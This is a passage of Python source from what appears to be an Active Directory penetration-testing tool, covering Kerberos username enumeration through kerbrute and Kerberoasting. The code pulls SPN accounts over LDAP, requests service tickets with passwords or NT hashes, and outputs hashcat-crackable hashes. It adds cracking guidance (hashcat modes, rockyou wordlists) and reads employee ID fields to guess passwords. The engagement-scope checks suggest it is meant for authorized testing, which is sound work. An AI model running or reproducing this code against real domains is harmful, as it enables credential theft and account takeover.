        return exec_fn(cmd, timeout)

    # Preferred: stream kerbrute stdout so the counter advances during the run.
    if spawn is not None:
        try:
            with dashboard.live_session():
                streamed = _stream_userenum_into_dashboard(
                    spawn,
                    cmd,
                    timeout,
                    domain,
                    dashboard,
                    total=total,
                    cancellation=cancellation,
                    early_stop=early_stop,
                )
            if streamed is not None:
                if streamed.timed_out:
                    # Mirror the blocking path's contract so the caller's
                    # TimeoutExpired recovery branch fires identically.
                    raise subprocess.TimeoutExpired(
                        cmd=cmd, timeout=timeout, output=streamed.stdout
                    )
                return streamed
            # spawn returned None -- fall through to the blocking fallback.
        except subprocess.TimeoutExpired:
            raise
        except Exception:  # noqa: BLE001 -- streaming/LiveSession setup failed
            # Fall through to the blocking fallback so enumeration still runs.
            pass

    def _safe_update(dash: "ProgressDashboard") -> None:
        try:
            dash.update(done=count_found())
        except Exception:  # noqa: BLE001 -- a render error must not abort the run
            pass

    # Fallback: blocking call in a worker thread, counter polled from the -o
    # file. ``call_started`` flips to True the instant the future is created,
    # so we can tell a dashboard/LiveSession setup failure (fail-safe fallback)
    # apart from a failure raised by ``exec_fn`` itself (must propagate).
    call_started = False
    try:
        with dashboard.live_session():
            with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
                fut = pool.submit(exec_fn, cmd, timeout)
                call_started = True
                while not fut.done():
                    _safe_update(dashboard)
                    _time.sleep(0.25)
                result = fut.result()  # re-raises worker exceptions here
                _safe_update(dashboard)
                return result
    except Exception:  # noqa: BLE001
        if call_started:
            # ``exec_fn`` (or its worker plumbing) raised -- propagate to the
            # caller's existing try/except. Do NOT re-run kerbrute.
            raise
        # Dashboard / LiveSession failed before the call started -- fall back to
        # a plain blocking call so enumeration still completes.
        return exec_fn(cmd, timeout)


def _format_auth_mode(password: Optional[str], hashes: Optional[str]) -> str:
    """Return a user-facing authentication mode string."""
    if hashes:
        return "NT hash (pass-the-hash)"
    if password:
        return "Password"
    return "No credential"


def _render_roast_summary(
    *,
    title: str,
    rows: list[tuple[str, str, str, str]],
) -> None:
    """Render the per-user result table for a roasting operation.

    Args:
        title: Table title (e.g. "Kerberoast Results").
        rows: Sequence of ``(user_display, status, etype, detail)`` tuples
              already formatted for display.
    """
    if not rows:
        return
    table = Table(title=title, header_style="bold")
    table.add_column("User", overflow="fold")
    table.add_column("Result")
    table.add_column("Encryption", justify="center")
    table.add_column("Detail", overflow="fold")
    for user_display, status, etype, detail in rows:
        table.add_row(user_display, status, _styled_etype(etype), detail)
    print_table(table)


# Hashcat etype index → display label.
_ETYPE_LABEL: dict[str, str] = {
    "17": "AES-128",
    "18": "AES-256",
    "23": "RC4-HMAC",
}

# Hashcat modes differ between TGS-REP (kerberoast) and AS-REP (asreproast).
#   kerberoast:  RC4=13100  AES-128=19600  AES-256=19700
#   asreproast:  RC4=18200  AES-128=32100  AES-256=32200
_HASHCAT_MODES: dict[str, dict[str, str]] = {
    "kerberoast": {"23": "13100", "17": "19600", "18": "19700"},
    "asreproast": {"23": "18200", "17": "32100", "18": "32200"},
}


def _extract_etype(hash_line: Optional[str]) -> str:
    """Best-effort extraction of the etype label from a hashcat roast line."""
    if not hash_line:
        return "—"
    match = re.search(r"\$krb5(?:tgs|asrep)\$(\d+)\$", hash_line)
    if not match:
        return "—"
    return _ETYPE_LABEL.get(match.group(1), f"etype {match.group(1)}")


def _extract_etype_key(hash_line: Optional[str]) -> Optional[str]:
    """Return the raw etype number string from a roast hash line, or None."""
    if not hash_line:
        return None
    match = re.search(r"\$krb5(?:tgs|asrep)\$(\d+)\$", hash_line)
    return match.group(1) if match else None


def _styled_etype(label: str) -> str:
    """Wrap an etype label in Rich markup: RC4=green (fast), AES=yellow (slow)."""
    if label.startswith("RC4"):
        return f"[bold green]{label}[/bold green]"
    if label.startswith("AES"):
        return f"[bold yellow]{label}[/bold yellow]"
    return label


def _render_etype_advisory(
    etype_keys: list[str], roast_type: str = "kerberoast"
) -> None:
    """Print a cracking-difficulty advisory when AES tickets are present.

    RC4 (etype 23) cracks in minutes on consumer GPU.
    AES-128/256 (etypes 17/18) is ~200× slower — relevant for operator planning.
    """
    has_aes = any(k in ("17", "18") for k in etype_keys)
    has_rc4 = "23" in etype_keys
    if not has_aes:
        return

    modes = _HASHCAT_MODES.get(roast_type, _HASHCAT_MODES["kerberoast"])
    lines: list[str] = []

    if has_rc4 and has_aes:
        lines.append(
            "[bold yellow]Mixed encryption[/bold yellow]:"
            " RC4 and AES tickets recovered."
        )
        lines.append(
            f"  [green]RC4-HMAC[/green]  → hashcat mode [bold]{modes['23']}[/bold]"
            "  — cracks in minutes on consumer GPU"
        )
        lines.append(
            f"  [yellow]AES-128[/yellow]   → hashcat mode [bold]{modes['17']}[/bold]"
            "  — ~200× slower than RC4"
        )
        lines.append(
            f"  [yellow]AES-256[/yellow]   → hashcat mode [bold]{modes['18']}[/bold]"
            "  — ~200× slower than RC4"
        )
        lines.append(
            "\n[dim]Crack RC4 hashes first."
            " AES requires a targeted wordlist or GPU cluster.[/dim]"
        )
    else:
        lines.append("[bold yellow]All tickets use AES encryption.[/bold yellow]")
        lines.append(
            f"  [yellow]AES-128[/yellow]  → hashcat mode [bold]{modes['17']}[/bold]"
        )
        lines.append(
            f"  [yellow]AES-256[/yellow]  → hashcat mode [bold]{modes['18']}[/bold]"
        )
        lines.append(
            "\n[dim]AES cracking is ~200× slower than RC4. Use a focused wordlist "
            "(e.g. rockyou + rules) or a dedicated GPU rig. "
            "Weak or default passwords still crack quickly.[/dim]"
        )

    print_panel(
        "\n".join(lines),
        title="[bold yellow]⚠  Cracking Difficulty[/bold yellow]",
        border_style="yellow",
    )


@dataclass(frozen=True)
class KerberosTicketArtifact:
    """Kerberos ticket artefact discovered in a workspace.

    Attributes:
        principal: Optional principal inferred from filename or metadata.
        path: Absolute path to the artefact.
        kind: Artefact kind (ccache/kirbi/keytab/unknown).
    """

    principal: Optional[str]
    path: Path
    kind: str


class KerberosEnumerationMixin:
    """Kerberos enumeration operations.

    This mixin is composed by :class:`adscan_internal.services.enumeration.EnumerationService`.
    """

    def __init__(self, parent_service):
        """Initialize Kerberos enumeration mixin.

        Args:
            parent_service: Parent EnumerationService instance.
        """
        self.parent = parent_service
        self.logger = parent_service.logger

    @requires_auth(AuthMode.AUTHENTICATED)
    def discover_ticket_artifacts(
        self,
        workspace_dir: str,
        domain: str,
        *,
        scan_id: Optional[str] = None,
    ) -> list[KerberosTicketArtifact]:
        """Discover Kerberos ticket artefacts within the workspace.

        This searches common locations like:
        - ``<workspace>/domains/<domain>/kerberos/tickets`` (new layout)
        - ``<workspace>/domains/<domain>/kerberos`` (legacy layout)

        Args:
            workspace_dir: Workspace root directory.
            domain: Target domain name.
            scan_id: Optional scan id for progress emission.

        Returns:
            List of ticket artefacts discovered.
        """
        root = Path(workspace_dir).expanduser().resolve()
        tickets_root = root / "domains" / domain / "kerberos"
        candidates = [
            tickets_root / "tickets",
            tickets_root,
        ]

        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberos_artifacts",
            progress=0.0,
            message=f"Searching Kerberos artefacts for {domain}",
        )

        artifacts: list[KerberosTicketArtifact] = []
        for directory in candidates:
            if not directory.exists() or not directory.is_dir():
                continue
            artifacts.extend(self._scan_ticket_dir(directory))

        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberos_artifacts",
            progress=1.0,
            message=f"Kerberos artefact discovery completed: {len(artifacts)} found",
        )
        return artifacts

    def _scan_ticket_dir(self, directory: Path) -> list[KerberosTicketArtifact]:
        """Scan a directory for ticket artefacts.

        Args:
            directory: Directory to scan.

        Returns:
            List of artifacts.
        """
        artifacts: list[KerberosTicketArtifact] = []
        for path in directory.rglob("*"):
            if not path.is_file():
                continue

            kind = self._infer_ticket_kind(path)
            if kind == "unknown":
                continue

            principal = self._infer_principal(path)
            artifacts.append(
                KerberosTicketArtifact(
                    principal=principal,
                    path=path.resolve(),
                    kind=kind,
                )
            )
        return artifacts

    @staticmethod
    def _infer_ticket_kind(path: Path) -> str:
        """Infer artefact kind from filename suffix."""
        suffix = path.suffix.lower()
        if suffix in (".ccache", ".cache"):
            return "ccache"
        if suffix == ".kirbi":
            return "kirbi"
        if suffix == ".keytab":
            return "keytab"
        return "unknown"

    @staticmethod
    def _infer_principal(path: Path) -> Optional[str]:
        """Best-effort principal inference from filename.

        We intentionally keep this heuristic minimal to avoid false positives.
        """
        name = path.name
        if "@" in name:
            # Example: administrator@domain.ccache
            return name.split("@", 1)[0]
        return None

    def _parse_userenum_output(self, text: str, domain: str) -> list[str]:
        """Extract unique usernames from kerbrute ``userenum`` output text.

        Kerbrute streams ``VALID USERNAME`` lines to both stdout and its ``-o``
        output file, e.g.::

            [+] VALID USERNAME: user@domain.local

        This is the single source of truth for parsing those lines. It is used
        by the success path (parsing the on-disk ``-o`` file) and by the
        timeout / non-zero-returncode recovery paths (parsing partial stdout
        and/or the partial ``-o`` file), so behaviour stays identical across
        all of them.

        Args:
            text: Raw kerbrute output (stdout or ``-o`` file contents).
            domain: Target Active Directory domain, used to anchor the
                ``user@domain`` extraction regex.

        Returns:
            List of unique usernames (lowercase), in first-seen order.
        """
        return _parse_userenum_output_lines(text.splitlines(), domain)

    def _recover_partial_userenum(
        self,
        stdout: object,
        output_file: Path,
        domain: str,
    ) -> list[str]:
        """Recover usernames found before a timeout / non-zero exit.

        Unions the usernames parsed from the (partial) process ``stdout`` and
        the (partial, possibly locked) on-disk ``-o`` file, deduplicating by
        the canonical user identity via :meth:`_parse_userenum_output`. Reads
        are fully defensive: any failure degrades to whatever was recovered so
        far (ultimately ``[]``), never raising into the caller's error branch.

        Args:
            stdout: The process/exception ``stdout`` (may be ``None`` or bytes).
            output_file: Path to the kerbrute ``-o`` output file.
            domain: Target Active Directory domain.

        Returns:
            List of unique usernames (lowercase), in first-seen order, unioned
            across both sources.
        """
        recovered: list[str] = []
        seen: set[str] = set()

        def _ingest(text: str) -> None:
            for user in self._parse_userenum_output(text, domain):
                if user in seen:
                    continue
                seen.add(user)
                recovered.append(user)

        # Source 1: partial stdout captured on the process / exception.
        try:
            if stdout:
                if isinstance(stdout, bytes):
                    stdout_text = stdout.decode("utf-8", errors="ignore")
                else:
                    stdout_text = str(stdout)
                _ingest(stdout_text)
        except Exception:  # noqa: BLE001 -- recovery must never raise.
            pass

        # Source 2: the on-disk -o file (same file _count_found reads live).
        try:
            file_text = output_file.read_text(encoding="utf-8", errors="ignore")
            _ingest(file_text)
        except OSError:
            pass
        except Exception:  # noqa: BLE001 -- recovery must never raise.
            pass

        return recovered

    def _emit_userenum_response_distribution(
        self,
        stdout: object,
        output_file: Path,
        domain: str,
        candidate_count: int,
    ) -> None:
        """Log the AS-REQ response-code distribution of a completed enum run.

        Turns an opaque ``✓ users 0 ⚠ errors 0`` outcome into a diagnosable
        one: the counts distinguish a genuine 0-result (candidates answered
        ``C_PRINCIPAL_UNKNOWN``) from a silent transport failure (no
        per-candidate responses at all). Best-effort and defensive -- a parse
        failure never disturbs the enumeration result.

        Prefers the on-disk ``-o`` file (the authoritative record kerbrute
        writes one attempt line into per candidate with ``-v``); falls back to
        the process ``stdout`` when the file is empty/unavailable.
        """
        try:
            lines: list[str] = []
            try:
                file_text = output_file.read_text(encoding="utf-8", errors="ignore")
                lines = file_text.splitlines()
            except OSError:
                lines = []
            if not lines and stdout:
                if isinstance(stdout, bytes):
                    stdout_text = stdout.decode("utf-8", errors="ignore")
                else:
                    stdout_text = str(stdout)
                lines = stdout_text.splitlines()

            dist = _classify_userenum_response_distribution(lines)
            print_info_debug(
                _format_userenum_response_distribution(
                    dist,
                    marked_domain=mark_sensitive(str(domain), "domain"),
                    candidate_count=candidate_count,
                )
            )
        except Exception:  # noqa: BLE001 -- diagnostics must never raise.
            pass

    @requires_auth(AuthMode.UNAUTHENTICATED)
    def enumerate_users_kerberos(
        self,
        domain: str,
        pdc: str,
        *,
        wordlist: str,
        kerbrute_path: str,
        output_file: Path,
        executor: CommandExecutor | None = None,
        spawn: "SpawnCommand | None" = None,
        scan_id: Optional[str] = None,
        timeout: int = 300,
        auth_mode: AuthMode = AuthMode.UNAUTHENTICATED,
        cancellation: "CooperativeCancellation | None" = None,
        early_stop: "KerberosEarlyStopSupervisor | None" = None,
    ) -> List[str]:
        """Enumerate users via Kerberos without LDAP access.

        This method wraps ``kerbrute userenum`` to perform username
        enumeration using Kerberos pre-authentication.

        The CLI is responsible for interactive wordlist selection and
        workspace layout; this helper focuses on command construction,
        execution, and parsing the resulting user list.

        Args:
            domain: Target Active Directory domain.
            pdc: Primary Domain Controller IP/hostname.
            wordlist: Path to the username wordlist.
            kerbrute_path: Full path to the ``kerbrute`` binary.
            output_file: Path where kerbrute should write its log/output.
            executor: Optional command executor, mainly for testing and as the
                blocking fail-safe fallback when ``spawn`` is unavailable.
            spawn: Optional ``shell.spawn_command``-shaped callable. When
                provided, kerbrute's stdout is STREAMED so the live "found N"
                counter advances during the run (the reliable source --
                kerbrute buffers its ``-o`` file). Threaded in by the CLI.
            scan_id: Optional scan identifier for progress emission.
            timeout: Command timeout in seconds.
            auth_mode: Authentication mode for the @requires_auth gate. This
                operation needs no credential, so it defaults to
                ``UNAUTHENTICATED``; callers on the unauth path pass it
                explicitly to suppress the decorator's "assuming authenticated"
                debug line.
            cancellation: Optional cooperative-cancellation token (see
                ``adscan_internal.services.cooperative_cancellation``). On a
                large wordlist this run can take minutes to hours; when the
                operator (Ctrl+C) or the platform ("Stop" sentinel) requests
                an early stop mid-run, the kerbrute process is stopped and
                the usernames found BEFORE the stop are returned -- the scan
                continues with that partial list rather than aborting. Kept
                ``None`` by default so existing callers are unaffected; only
                the CLI's main wordlist-driven entry point wires a token.
            early_stop: Optional :class:`KerberosEarlyStopSupervisor` for the
                auto-detect broad sweep. When provided, the run streams the
                LARGE username wordlist and stops DYNAMICALLY as soon as the
                supervisor's target / idle / hard-cap policy fires (via the same
                partial-recovery ``cancelled`` path as ``cancellation``). The
                subprocess wall-clock budget is pinned to the supervisor's hard
                cap so the run terminates even if the stream stalls silently.
                Kept ``None`` for every ordinary wordlist-driven run.

        Returns:
            List of unique usernames (lowercase) discovered.
        """

        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberos_user_enumeration",
            progress=0.0,
            message=f"Enumerating users via Kerberos on {domain}",
        )

        # Engagement scope: kerbrute is a separate process, so neither the
        # sign-in guard nor the egress backstop sees what it sends. It is
        # pointed at one domain controller, asked about here, right before the
        # child starts (a Kerberos exchange is a directory contact).
        from adscan_internal.services.engagement_scope import Contact  # noqa: PLC0415
        from adscan_internal.services.engagement_scope_targets import (  # noqa: PLC0415
            subprocess_host_in_scope,
        )

        if not subprocess_host_in_scope(
            None,
            pdc,
            surface="kerberos_user_enumeration",
            what="Kerberos user enumeration",
            domain=domain,
            contact=Contact("kerberos"),
        ):
            self.parent._emit_progress(
                scan_id=scan_id,
                phase="kerberos_user_enumeration",
                progress=1.0,
                message="Kerberos user enumeration not run",
            )
            return []
        # The word list is the gate on the names: a name the client excluded is
        # never in it.
        wordlist, scope_wordlist_copy = _userenum_wordlist_in_scope(
            wordlist, domain=domain, output_file=output_file
        )
        if not wordlist:
            self.parent._emit_progress(
                scan_id=scan_id,
                phase="kerberos_user_enumeration",
                progress=1.0,
                message="Kerberos user enumeration not run",
            )
            return []

        # Build kerbrute command. ``-v`` makes kerbrute log ONE line per
        # ATTEMPTED username (valid AND invalid) -- empirically confirmed
        # against lab.local @ 10.99.0.1 (kerbrute v1.0.3). Counting those lines
        # drives a DETERMINATE ``tested / N`` progress bar (N = userlist size)
        # instead of an opaque "found N" spinner. The downstream username parse
        # is ``VALID USERNAME``-anchored (see _parse_userenum_output_lines), so
        # the invalid lines ``-v`` adds to BOTH stdout and the ``-o`` file are
        # ignored for credential capture and never mis-reported as valid.
        # ``--threads`` -- Go default is 10 (~11 candidates/sec observed).
        # KERBRUTE_THREADS is a 5x bump, still RTT-bound against a single DC
        # (see the SSOT throughput/ETA block above this method's class).
        cmd = (
            f"{shlex.quote(kerbrute_path)} userenum -v "
            f"--threads {KERBRUTE_THREADS} "
            f"-d {shlex.quote(domain)} "
            f"--dc {shlex.quote(pdc)} "
            f"{shlex.quote(wordlist)} "
            f"-o {shlex.quote(str(output_file))}"
        )

        exec_fn = executor or _default_executor

        self.logger.info(
            "Executing Kerberos user enumeration",
            extra={"domain": domain, "pdc": pdc},
        )

        # Upfront patience notice -- threshold-gated on the wordlist size.
        # Silent for small lists; a single line under non-interactive runs.
        try:
            candidate_count = sum(
                1
                for _ in open(wordlist, encoding="utf-8", errors="ignore")
            )
        except OSError:
            candidate_count = 0

        # Expand the subprocess timeout to cover the projected run (hard-cap
        # ~6h), flooring at the caller's own timeout so small-wordlist callers
        # (the 180s/300s CN-inference and format-inference validation paths)
        # are unaffected. Without this, an opted-in full statistically-likely
        # run would be killed at the caller's flat 300s long before it could
        # finish.
        effective_timeout = estimate_kerbrute_subprocess_timeout_seconds(
            candidate_count, floor_seconds=timeout
        )

        # Auto-detect broad sweep: pin the wall-clock budget to the supervisor's
        # hard cap. ``should_cancel`` is only polled BETWEEN streamed lines, so a
        # silent stall (no output at all) would never trigger the idle/target
        # policy -- this guarantees termination regardless, and avoids expanding
        # to the multi-hour projection for the ~1M-candidate broad list.
        if early_stop is not None:
            effective_timeout = max(1, int(early_stop.hard_cap_seconds))
            early_stop.start()

        try:
            maybe_show_patience_notice(
                PatienceNoticeConfig(
                    operation="Kerberos user enumeration",
                    unit="candidate usernames",
                    threshold=5000,
                    env_var="ADSCAN_PATIENCE_THRESHOLD_USERENUM",
                ),
                count=candidate_count,
                non_interactive=is_non_interactive(),
                rate_per_second=estimate_kerbrute_throughput_per_sec(),
            )
        except Exception:  # noqa: BLE001 -- notice must never abort the scan
            pass

        def _count_found() -> int:
            """Count VALID-USERNAME lines kerbrute streams into the -o file.

            ``VALID USERNAME``-anchored: with ``-v`` the ``-o`` file also holds
            ``[!] ... - User does not exist`` lines (which contain ``@domain``),
            so a bare ``@`` test would over-count. Used only by the blocking
            fallback's "found N" poll.
            """
            try:
                return sum(
                    1
                    for line in output_file.read_text(
                        encoding="utf-8", errors="ignore"
                    ).splitlines()
                    if _KERBRUTE_VALID_USERNAME_MARKER in line
                )
            except OSError:
                return 0

        try:
            # Indeterminate live dashboard. The blocking ``exec_fn`` runs in a
            # worker thread so the spinner + "found N" tick while it blocks;
            # LiveSession falls back to inline logging on non-TTY/CI itself.
            # FAIL-SAFE: a dashboard render/update error must never abort the
            # enumeration -- the helper falls back to a direct blocking call.
            result = _run_userenum_with_dashboard(
                exec_fn,
                cmd,
                effective_timeout,
                _count_found,
                spawn=spawn,
                domain=domain,
                total=candidate_count or None,
                cancellation=cancellation,
                early_stop=early_stop,
            )
        except subprocess.TimeoutExpired as exc:
            # Recover users found before the timeout fired. kerbrute streams
            # VALID-USERNAME lines to stdout AND the -o file; on timeout we
            # union both partial sources instead of discarding everything (the
            # old behaviour falsely reported "no valid usernames").
            recovered = self._recover_partial_userenum(
                getattr(exc, "stdout", None) or getattr(exc, "output", None),
                output_file,
                domain,
            )
            self.logger.error(
                "Kerberos user enumeration timed out",
                extra={"domain": domain, "pdc": pdc, "recovered": len(recovered)},
            )
            self.parent._emit_progress(
                scan_id=scan_id,
                phase="kerberos_user_enumeration",
                progress=1.0,
                message=(
                    "Kerberos user enumeration timed out "
                    f"({len(recovered)} user(s) recovered before timeout)"
                    if recovered
                    else "Kerberos user enumeration timed out"
                ),
            )
            return recovered
        except Exception as exc:  # pragma: no cover - defensive
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            self.logger.exception(
                "Unexpected error during Kerberos user enumeration",
                extra={"domain": domain, "pdc": pdc},
            )
            self.parent._emit_progress(
                scan_id=scan_id,
                phase="kerberos_user_enumeration",
                progress=1.0,
                message="Kerberos user enumeration failed",
            )
            return []
        finally:
            _remove_userenum_scope_copy(scope_wordlist_copy)

        if getattr(result, "cancelled", False):
            # An early stop fired mid-run: either the operator (Ctrl+C) / platform
            # ("Stop" sentinel), OR -- on the auto-detect broad sweep -- the
            # early-stop supervisor's target/idle/hard-cap policy. Both are a STOP,
            # never an abort: recover the usernames found before the stop the same
            # way a timeout's partial output is recovered and continue with them.
            recovered = self._recover_partial_userenum(
                getattr(result, "stdout", None),
                output_file,
                domain,
            )
            stop_reason = getattr(early_stop, "stop_reason", None)
            self.logger.info(
                "Kerberos user enumeration stopped early",
                extra={
                    "domain": domain,
                    "pdc": pdc,
                    "recovered": len(recovered),
                    "stop_reason": stop_reason or "operator_or_platform",
                },
            )
            self.parent._emit_progress(
                scan_id=scan_id,
                phase="kerberos_user_enumeration",
                progress=1.0,
                message=(
                    "Kerberos user enumeration stopped early "
                    f"({len(recovered)} user(s) found before stopping)"
                    if recovered
                    else "Kerberos user enumeration stopped early (no users found yet)"
                ),
            )
            return recovered

        if result.returncode != 0:
            # A non-zero exit can still follow a partially populated -o file
            # (kerbrute found valid users, then died). Recover them from
            # stdout + the -o file rather than discarding everything.
            recovered = self._recover_partial_userenum(
                getattr(result, "stdout", None),
                output_file,
                domain,
            )
            self.logger.warning(
                "Kerberos user enumeration command failed",
                extra={
                    "domain": domain,
                    "pdc": pdc,
                    "returncode": result.returncode,
                    "stdout": result.stdout,
                    "stderr": result.stderr,
                    "recovered": len(recovered),
                },
            )
            self.parent._emit_progress(
                scan_id=scan_id,
                phase="kerberos_user_enumeration",
                progress=1.0,
                message=(
                    "Kerberos user enumeration failed "
                    f"({len(recovered)} user(s) recovered)"
                    if recovered
                    else "Kerberos user enumeration failed"
                ),
            )
            return recovered

        # Parse discovered usernames. The kerbrute ``-o`` file is the on-disk
        # record and stays authoritative, but we UNION it with the process
        # stdout (which the streaming path captured live) via the shared
        # recovery helper. When both agree the result is identical to parsing
        # the file alone; the union only adds robustness when one source is
        # missing or partial (e.g. a buffered ``-o`` file that never flushed a
        # late hit before exit). Reads are fully defensive.
        usernames = self._recover_partial_userenum(
            getattr(result, "stdout", None),
            output_file,
            domain,
        )

        # Diagnostic: surface the AS-REQ response-code distribution so a
        # completed run that found no users is DIAGNOSABLE (genuine miss vs.
        # silent transport failure) instead of an opaque "users 0 errors 0".
        self._emit_userenum_response_distribution(
            getattr(result, "stdout", None),
            output_file,
            domain,
            candidate_count,
        )

        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberos_user_enumeration",
            progress=1.0,
            message=f"Kerberos user enumeration completed: {len(usernames)} user(s) found",
        )
        self.logger.info(
            "Kerberos user enumeration completed",
            extra={"domain": domain, "count": len(usernames)},
        )
        return usernames

    @requires_auth(AuthMode.AUTHENTICATED)
    def kerberoast(
        self,
        domain: str,
        pdc: str,
        username: str,
        password: Optional[str] = None,
        hashes: Optional[str] = None,
        *,
        auth_domain: Optional[str] = None,
        usersfile: Optional[Path] = None,
        workspace_dir: str = "",
        domains_data: dict | None = None,
        sync_clock: Callable[[str], Any] | None = None,
        output_file: Optional[Path] = None,
        scan_id: Optional[str] = None,
        timeout: int = 300,  # noqa: ARG002 — kept for back-compat; native path manages its own timeouts.
        identifier_sink: Callable[[str, tuple[str, ...]], None] | None = None,
    ) -> List[KerberoastHash]:
        """Perform Kerberoasting natively via kerbad (no impacket scripts).

        Workflow (single code path, same-domain and cross-realm):
            1. Enumerate SPN-bearing users over LDAP (LDAPS preferred, Kerberos auth).
            2. Build a ``KerberosConfig`` from the supplied credential.
            3. Use ``kerberos_transport.kerberoast_users`` to obtain TGS material
               in hashcat ``$krb5tgs$`` format.

        Args:
            domain: Target domain (where SPNs live).
            pdc: Primary Domain Controller for ``domain``.
            username: sAMAccountName of the authenticating user.
            password: Plaintext password (mutually optional with ``hashes``).
            hashes: NTLM hashes (LM:NT or NT) for pass-the-hash auth.
            auth_domain: Domain the credential belongs to.  Defaults to ``domain``.
            usersfile: Optional file narrowing the roast to a specific target
                set (an attack-path step targeting one principal). Its entries
                are intersected with the LDAP SPN enumeration, so only enabled,
                SPN-bearing accounts present in both are roasted. When ``None``
                or empty, every enumerated SPN user is roasted (the standalone
                domain-wide command).
            workspace_dir: Workspace root directory for environment preparation.
            domains_data: Per-domain configuration mapping.
            sync_clock: Optional hook to sync clock with the PDC.
            output_file: Optional file where hashcat lines are written.
            scan_id: Optional scan identifier for progress emission.
            timeout: Legacy parameter, ignored.

        Returns:
            List of :class:`KerberoastHash` entries (hashcat ``$krb5tgs$`` lines).

        Raises:
            ValueError: If neither password nor hashes provided.
        """
        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberoasting",
            progress=0.0,
            message=f"Starting Kerberoasting attack on {domain}",
        )

        if not password and not hashes:
            raise ValueError(
                "Either password or hashes must be provided for Kerberoasting"
            )

        normalized_auth_domain = str(auth_domain or domain).strip() or domain
        cross_realm = normalized_auth_domain.lower() != domain.lower()

        marked_domain = mark_sensitive(domain, "domain")
        marked_user = mark_sensitive(username, "user")
        marked_pdc = mark_sensitive(str(pdc), "ip")

        cross_realm_note = " · cross-realm" if cross_realm else ""
        print_info_verbose(
            f"Kerberoast · KDC {marked_pdc} · "
            f"{marked_user}@{mark_sensitive(normalized_auth_domain, 'domain')} · "
            f"{_format_auth_mode(password, hashes)}{cross_realm_note}"
        )

        self.logger.info(
            "Executing Kerberoasting attack",
            extra={
                "domain": domain,
                "pdc": pdc,
                "username": username,
                "has_password": bool(password),
                "has_hashes": bool(hashes),
                "cross_realm": cross_realm,
                "engine": "kerbad_native",
            },
        )

        hashes_list = self._kerberoast_via_ldap(
            domain=domain,
            pdc=pdc,
            username=username,
            password=password,
            hashes=hashes,
            auth_domain=normalized_auth_domain,
            usersfile=usersfile,
            output_file=output_file,
            workspace_dir=workspace_dir,
            domains_data=domains_data,
            sync_clock=sync_clock,
            identifier_sink=identifier_sink,
        )

        self.logger.info(
            "Kerberoasting completed: %s hash(es) extracted",
            len(hashes_list),
            extra={
                "domain": domain,
                "auth_domain": normalized_auth_domain,
                "count": len(hashes_list),
                "engine": "kerbad_native",
            },
        )

        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberoasting",
            progress=1.0,
            message=f"Kerberoasting completed: {len(hashes_list)} hash(es) found",
        )

        if hashes_list:
            print_success(
                f"Recovered {len(hashes_list)} service ticket hash(es) for {marked_domain}."
            )
        else:
            print_warning(f"No Kerberoast hashes recovered for {marked_domain}.")

        return hashes_list

    def _kerberoast_via_ldap(
        self,
        *,
        domain: str,
        pdc: str,
        username: str,
        password: Optional[str],
        hashes: Optional[str],
        auth_domain: str,
        usersfile: Optional[Path] = None,
        output_file: Optional[Path],
        workspace_dir: str = "",
        domains_data: dict | None = None,
        sync_clock: Callable[[str], Any] | None = None,
        identifier_sink: Callable[[str, tuple[str, ...]], None] | None = None,
    ) -> List[KerberoastHash]:
        """Enumerate roastable users via LDAP and request TGS tickets via kerbad.

        Phase 1 (LDAP enumeration) uses ADscanLDAPConnection.
        Phase 2 (TGT + TGS-REQ per SPN) calls
        ``kerberos_transport.kerberoast_users``.

        Same-domain and cross-realm flows share this code path; the
        ``cross_domain`` flag inside kerbad is selected automatically based
        on ``auth_domain`` vs ``domain``.

        AES-only environments are handled by the kerbad transport's
        ETYPE-INFO2 salt probe; ``etypes=[18, 17, 23]`` is offered when only
        a password is available so AES is preferred when supported.
        """
        domains_data_obj: object = domains_data or {}
        workspace_root = str(workspace_dir or "").strip()
        sync_clock_fn = sync_clock

        kerberos_ready = self._prepare_roasting_kerberos_environment(
            operation_name="kerberoast",
            target_domain=domain,
            workspace_dir=workspace_root,
            username=username,
            user_domain=auth_domain,
            credential=password or hashes,
            dc_ip=pdc,
            domains_data=domains_data_obj,
            sync_clock=sync_clock_fn,
        )
        if not kerberos_ready:
            return []

        domains_data = domains_data_obj if isinstance(domains_data_obj, dict) else {}
        domain_data = (
            domains_data.get(domain, {}) if isinstance(domains_data, dict) else {}
        )
        endpoints = resolve_ldap_target_endpoints(
            target_domain=domain,
            domain_data={**domain_data, "pdc": pdc or domain_data.get("pdc")},
            kerberos_ready=True,
        )
        dc_address = str(pdc or endpoints.dc_address or "").strip()
        if not dc_address:
            return []

        print_info("Enumerating SPN-bearing users via LDAP...")

        # The directory-side form of the cross-tier roastability predicate. A
        # computer-only negation is NOT enough: a managed service account has
        # its own objectCategory, so it passes that filter and would have a
        # service ticket requested for it, producing 4769 noise and a hash
        # nobody can crack (its password is directory-generated, 240 random
        # characters). The shared fragment excludes both classes.
        search_filter = ROASTABLE_SPN_LDAP_FILTER
        attributes = [
            "sAMAccountName",
            "userAccountControl",
            "memberOf",
            "pwdLastSet",
            "lastLogon",
            "objectClass",
        ]
        # employeeID / employeeNumber (founder, 2026-11-18): read in the SAME
        # LDAP query (no extra round-trip) ONLY so the per-account context crack
        # can try a password a helpdesk set from them. They are handed to the
        # in-memory sink per account and never persisted, logged, sprayed or
        # reported. Read only when a sink wants them.
        if identifier_sink is not None:
            attributes.extend(["employeeID", "employeeNumber"])

        def _collect(connection: Any) -> list[dict[str, object]]:
            search_base = ",".join(
                f"DC={label}" for label in str(domain).split(".") if label.strip()
            )
            connection.search(
                search_base=search_base,
                search_filter=search_filter,
                attributes=attributes,
                search_scope="SUBTREE",
                paged_size=1000,
            )
            if not isinstance(connection.entries, list):
                print_info_debug(
                    "[kerberoast] LDAP enumeration returned no entries object "
                    f"(type={type(connection.entries).__name__}) for "
                    f"{mark_sensitive(str(domain), 'domain')}"
                )
                return []

            raw_entry_count = len(connection.entries)
            collected: list[dict[str, object]] = []
            for entry in connection.entries:
                raw_mapping = entry.entry_attributes_as_dict
                mapping = raw_mapping if isinstance(raw_mapping, dict) else {}
                user_account_control = int(
                    self._first_attribute_value(mapping, "userAccountControl") or 0
                )
